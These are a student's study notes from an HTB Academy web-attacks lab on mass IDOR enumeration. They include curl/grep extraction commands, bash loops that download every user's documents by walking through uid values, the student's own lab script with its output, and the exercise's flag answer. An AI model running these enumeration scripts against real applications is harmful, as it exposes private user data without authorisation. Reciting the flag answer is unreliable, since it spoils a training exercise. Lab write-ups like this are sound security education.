# Mass IDOR Enumeration

> **Module:** Web Attacks (HTB Academy, CPTS path)
> **Section:** Mass IDOR Enumeration
> **Status:** Read ✅ | Labs / practice: ⬜

---

## 1. Overview

- IDOR exploitation ranges from **easy** (basic ID changes) to **very challenging** (requires understanding how the app calculates references + how access control works).
- Progression this section covers:
  - **Basic enumeration** → **mass data gathering** → (later) **privilege escalation**.

---

## 2. Insecure Parameters — Identifying the Flaw

- Target: **Employee Manager** app, logged in as `uid=1`.
- Clicking **Documents** → `/documents.php?uid=1` → shows files like:

```
/documents/Invoice_1_09_2021.pdf
/documents/Report_1_10_2021.pdf
```

### 2.1 Static File IDOR (basic pattern)
- File names follow a **predictable pattern**: `<Type>_<uid>_<month>_<year>.pdf`.
- You *could* try fuzzing filenames directly, but this assumes you know all possible name prefixes (`Invoice`, `Report`, etc.) — **incomplete coverage**.

### 2.2 The Real Vulnerability — the `uid` Parameter
- The page sets the user ID via a **GET parameter**: `documents.php?uid=1`.
- If `uid` is used as a **direct reference** to pull employee records **without a back-end access check**, changing it should expose other users' data.
- Secure app → changing `uid` should return **Access Denied**.
- **Test:** Change to `?uid=2`.
  - Page *looks* the same (same layout/structure) — **don't be fooled by this**.
  - Checking the **actual file links** reveals **different files**:

```
/documents/Invoice_2_08_2020.pdf
/documents/Report_2_12_2020.pdf
```

  - Confirms: **no access control** — `uid` fully controls whose documents are shown.

> ⚠️ **Lesson:** Always check **page source / actual content / file size**, not just whether the page "looks" the same — a static-looking page can still be returning different underlying data.

- **Related variant:** a `uid_filter` parameter used to filter results — can sometimes be **manipulated or removed entirely** to show **all users' data at once**.

---

## 3. Mass Enumeration — Automating the Attack

Manually trying `uid=3`, `uid=4`, etc. doesn't scale to real environments with hundreds/thousands of users. Automate it.

### Step 1 — Find a unique marker in the HTML
- Use browser **element inspector** (Ctrl+Shift+C in Firefox) to view the link markup:

```html
<li class='pure-tree_link'><a href='/documents/Invoice_3_06_2020.pdf' target='_blank'>Invoice</a></li>
<li class='pure-tree_link'><a href='/documents/Report_3_01_2020.pdf' target='_blank'>Report</a></li>
```

- Pick a **unique, consistent string** to grep on — here, `<li class='pure-tree_link'>`.

### Step 2 — Extract links with curl + grep

```bash
curl -s "http://SERVER_IP:PORT/documents.php?uid=3" | grep "<li class='pure-tree_link'>"
```

### Step 3 — Clean extraction with a regex (better practice)

```bash
curl -s "http://SERVER_IP:PORT/documents.php?uid=3" | grep -oP "/documents.*?.pdf"
```

- `grep -oP` with a regex matching **between `/documents` and `.pdf`** gives you just the clean links — more reliable than manual string trimming.

### Step 4 — Loop over UIDs and download everything

```bash
#!/bin/bash

url="http://SERVER_IP:PORT"

for i in {1..10}; do
        for link in $(curl -s "$url/documents.php?uid=$i" | grep -oP "/documents.*?.pdf"); do
                wget -q $url/$link
        done
done
```

- Loops `uid=1` to `10`, grabs each user's document links, downloads them all with `wget`.
- **Result:** Full mass enumeration/exfiltration of all employees' documents via IDOR.

- Alternative tools mentioned: **Burp Intruder**, **ZAP Fuzzer**, or an equivalent **PowerShell** script.

---

## 4. Key Takeaways

- A page that **looks identical** after changing an ID parameter is **not proof of safety** — always diff the actual resource/content/links.
- **Predictable file naming** (uid + date) is itself a weakness (static file IDOR) even before touching the `uid` parameter.
- Once a single IDOR is confirmed, **automation turns it into mass data exposure** — this is where IDOR goes from "minor info leak" to "full data breach."
- A simple recipe for automating IDOR dumps:
  1. Identify the controlling parameter (e.g. `uid`).
  2. Identify a **unique string pattern** around the target data in the HTML/response.
  3. `curl` + `grep -oP` with a tight regex to extract clean links/data.
  4. Loop over the ID range and `wget`/download everything.
- Filter-style parameters (`uid_filter`) are just as risky as direct ID parameters — test if they can be **changed or stripped entirely**.

---

## 5. Methodology Checklist (reusable)

1. Identify the parameter controlling "whose data" is shown (`uid`, `user_id`, `account`, etc.).
2. Change the value and compare **actual underlying content**, not just page layout.
3. Note any **predictable naming pattern** in returned resources.
4. Find a **unique, stable string** near the target data to anchor extraction (grep marker).
5. Build an extraction regex (`grep -oP`) to cleanly pull just the resource links/values.
6. Script a loop over the ID range to automate retrieval (`curl` + `wget`, or Burp Intruder / ZAP Fuzzer).
7. Document scope/impact: how many records/users were exposed.

---

## 6. Things to Revisit / Work On

- [ ] Practice this exact curl/grep/wget chain on the HTB Employee Manager exercise
- [ ] Get comfortable with `grep -oP` regex patterns for different data (not just `.pdf`)
- [ ] Try the same enumeration using **Burp Intruder** (Sniper/Cluster bomb) for comparison
- [ ] Try writing the equivalent script in **PowerShell**
- [ ] Practice spotting "same-looking page, different underlying data" cases
- [ ] Next section: likely IDOR privilege escalation / encoded-reference exploitation
- [ ] Skills assessment for IDOR

---

## 7. My Notes

<!-- Add your own commands, regex patterns, and lab findings below -->

Question 1
Repeat what you learned in this section to get a list of documents of the first 20 user uid's in /documents.php, one of which should have a '.txt' file with the flag.

### i checked burpsuite for the request and parameter to be POST and uid=1
### i put the in idor.sh 
### content :
#!/bin/bash

url="http://154.57.164.71:30425"

for i in {1..20}; do
    echo "[*] uid=$i"
    links=$(curl -s -X POST "$url/documents.php" -d "uid=$i" | grep -oP "/documents.*?\.[a-zA-Z0-9]+")
    if [ -z "$links" ]; then
        echo "    no files found"
    fi
    for link in $links; do
        echo "    downloading: $url$link"
        wget -q "$url$link"
    done
done

> ls -la
flag_11dfa168ac8eb2958e38425728623c98.txt

> cat flag_11dfa168ac8eb2958e38425728623c98.txt
answer : HTB{4ll_f1l35_4r3_m1n3}